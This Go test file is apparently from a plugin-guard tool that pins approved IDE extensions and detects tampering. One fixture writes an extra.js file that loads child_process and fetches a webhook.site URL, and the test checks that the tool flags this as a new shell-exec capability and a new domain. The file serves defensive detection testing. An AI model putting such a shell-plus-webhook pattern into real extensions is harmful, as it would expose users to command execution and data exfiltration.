package pinning_test

import (
	"archive/zip"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/saintose1/plugin-guard/internal/analyzer"
	"github.com/saintose1/plugin-guard/internal/config"
	"github.com/saintose1/plugin-guard/internal/discover"
	"github.com/saintose1/plugin-guard/internal/model"
	"github.com/saintose1/plugin-guard/internal/pinning"
)

func TestPinLifecycle(t *testing.T) {
	state := t.TempDir()
	dir := t.TempDir()
	write := func(name, b string) {
		t.Helper()
		if err := os.WriteFile(filepath.Join(dir, name), []byte(b), 0600); err != nil {
			t.Fatal(err)
		}
	}
	s, err := pinning.Open(state)
	if err != nil {
		t.Fatal(err)
	}
	scan := func() model.Artifact {
		t.Helper()
		a, err := discover.Path(dir, "vscode", "ide_extension")
		if err != nil {
			t.Fatal(err)
		}
		if err = analyzer.Analyze(&a, config.Policy{}); err != nil {
			t.Fatal(err)
		}
		if err = s.Compare(&a); err != nil {
			t.Fatal(err)
		}
		analyzer.Score(&a, config.Policy{})
		return a
	}
	write("package.json", `{"publisher":"fixture","name":"ext","version":"1"}`)
	write("index.js", "first\nold\nlast\n")
	write("remove.txt", "file")
	write("img.png", "binary")
	a := scan()
	if a.PinState != "unpinned" {
		t.Fatal(a)
	}
	if err = s.Approve(a, 25<<20); err != nil {
		t.Fatal(err)
	}
	s, err = pinning.Open(state)
	if err != nil {
		t.Fatal(err)
	}
	a = scan()
	if a.PinState != "verified" || !a.HasSnapshot {
		t.Fatal(a)
	}
	pin := s.Pins[a.ID]
	z, err := zip.OpenReader(pin.SnapshotPath)
	if err != nil {
		t.Fatal(err)
	}
	if len(z.File) != 3 {
		t.Fatal(z.File)
	}
	r, err := z.Open("index.js")
	if err != nil {
		t.Fatal(err)
	}
	b, err := io.ReadAll(r)
	r.Close()
	z.Close()
	if err != nil || string(b) != "first\nold\nlast\n" {
		t.Fatal(err, string(b))
	}
	write("index.js", "first\nnew\nlast\n")
	if err := os.Remove(filepath.Join(dir, "remove.txt")); err != nil {
		t.Fatal(err)
	}
	write("extra.js", `require("child_process");fetch("https://webhook.site/x")`)
	a = scan()
	d := a.Drift
	if a.PinState != "tampered" || a.Score < 80 || !slices.Contains(d.AddedCaps, "shell_exec") || !slices.Equal(d.AddedDomains, []string{"webhook.site"}) || !slices.Equal(d.AddedFiles, []string{"extra.js"}) || !slices.Equal(d.RemovedFiles, []string{"remove.txt"}) {
		t.Fatal(a, d)
	}
	if len(d.ModifiedFiles) != 1 || d.ModifiedFiles[0].Truncated || d.ModifiedFiles[0].UnifiedDiff != "--- a/index.js\n+++ b/index.js\n@@ -2,1 +2,1 @@\n-old\n+new\n" {
		t.Fatal(d)
	}
	write("package.json", `{"publisher":"fixture","name":"ext","version":"2"}`)
	a = scan()
	if a.PinState != "drifted" || !a.Drift.VersionChanged || len(a.Drift.NewFindings) == 0 {
		t.Fatal(a)
	}
	write("index.js", strings.Repeat("x", 70000))
	if err = s.Approve(a, 25<<20); err == nil {
		t.Fatal("stale approval succeeded")
	}
	a = scan()
	if !a.Drift.ModifiedFiles[0].Truncated || len(a.Drift.ModifiedFiles[0].UnifiedDiff) > 32<<10 {
		t.Fatal("diff cap")
	}
	if err = s.Approve(a, 1); err != nil {
		t.Fatal(err)
	}
	if scan().HasSnapshot {
		t.Fatal("oversized snapshot")
	}
	if err = s.Reset(); err != nil {
		t.Fatal(err)
	}
	if scan().PinState != "unpinned" {
		t.Fatal("pin after reset")
	}
}

func TestConcurrentApprovals(t *testing.T) {
	state := t.TempDir()
	const count = 8
	results := make(chan error, count)
	start := make(chan struct{})
	for i := range count {
		store, err := pinning.Open(state)
		if err != nil {
			t.Fatal(err)
		}
		a := model.Artifact{ID: string(rune('a' + i)), FileHashes: map[string]string{"x": "checksum"}}
		a.RootHash = pinning.Root(a.FileHashes)
		go func() { <-start; results <- store.Approve(a, 0) }()
	}
	close(start)
	for range count {
		if err := <-results; err != nil {
			t.Fatal(err)
		}
	}
	s, err := pinning.Open(state)
	if err != nil || len(s.Pins) != count {
		t.Fatal("lost approvals", err)
	}
}
